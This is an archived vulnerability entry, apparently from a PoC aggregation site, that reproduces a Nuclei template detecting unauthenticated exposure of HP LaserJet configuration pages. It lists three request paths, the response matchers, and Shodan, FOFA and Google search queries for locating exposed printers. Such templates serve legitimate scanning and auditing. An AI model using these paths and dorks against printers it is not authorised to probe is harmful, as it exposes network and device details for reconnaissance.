---
title: 'hp-laserjet-config: HP LaserJet Configuration Exposure'
cve: ''
severity: 中危
type: ''
vendor: hp
product: hp laserjet config
published: '2026-01-27'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hp-laserjet-config.yaml
biupoc_url: https://poc.biu.life/ti/3la-DiAa1K8l7nTkBkrTWMUuVO8PFFc7bbx7GvdCRADHD8swzyVnp6LlV-4cMkeptE3lbbpORybdsaTElFG-wRRyAsClNLVP
references:
- https://pentest-tools.com/vulnerabilities-exploits/hp-laserjet-configuration-exposure_28730
- https://www.exploit-db.com/ghdb/8068
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hp-laserjet-config.yaml
- https://cve.imfht.com/poc_detail/872fd63fa05bbaffc8c6993cb895f7e0df71832a
---

# hp-laserjet-config: HP LaserJet Configuration Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3la-DiAa1K8l7nTkBkrTWMUuVO8PFFc7bbx7GvdCRADHD8swzyVnp6LlV-4cMkeptE3lbbpORybdsaTElFG-wRRyAsClNLVP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：hp laserjet config
- **收录日期**：2026-01-27
- **PoC 状态**：Public

## 描述

HP LaserJet printer web interface exposes sensitive configuration information without authentication.This includes device information, network configuration, SNMP settings, and other sensitive data that could be leveraged for further attacks or network reconnaissance.

## PoC

```yaml
id: hp-laserjet-config

info:
  name: HP LaserJet Configuration Exposure
  author: DhiyaneshDk
  severity: medium
  description: |
    HP LaserJet printer web interface exposes sensitive configuration information without authentication.This includes device information, network configuration, SNMP settings, and other sensitive data that could be leveraged for further attacks or network reconnaissance.
  reference:
    - https://support.hp.com/us-en/document/ish_4629476-1206130-16
    - https://h10032.www1.hp.com/ctg/Manual/c03137192.pdf
    - https://www.exploit-db.com/ghdb/6459
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    verified: true
    max-request: 3
    vendor: hp
    product: laserjet
    shodan-query: http.title:"HP LaserJet"
    fofa-query: title="HP LaserJet"
    google-query: intitle:"HP LaserJet" inurl:info_configuration
  tags: hp,laserjet,printer,iot,config,exposure,misconfig,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/hp/device/this.LCDispatcher?nav=hp.Config"
      - "{{BaseURL}}/info_configuration.html?tab=Home&menu=DevConfig"
      - "{{BaseURL}}/SSI/info_configuration.htm"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Configuration Page"
          - "Device Configuration"
          - "set_config_deviceinfo"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201a17e6b033db0c350bf4382a7de1fdf8caf9f6b5f160b4e13f62c34cba7781a2022100a628df5fa8881093ea4b94225a72fc838498da37f193dd096c59b59af5cb3679:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_hp-laserjet-config-hp-laserjet-configuration-exposure.yaml`](../../pocs/2026/2026_hp-laserjet-config-hp-laserjet-configuration-exposure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/hp-laserjet-configuration-exposure_28730
- https://www.exploit-db.com/ghdb/8068
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hp-laserjet-config.yaml
- https://cve.imfht.com/poc_detail/872fd63fa05bbaffc8c6993cb895f7e0df71832a
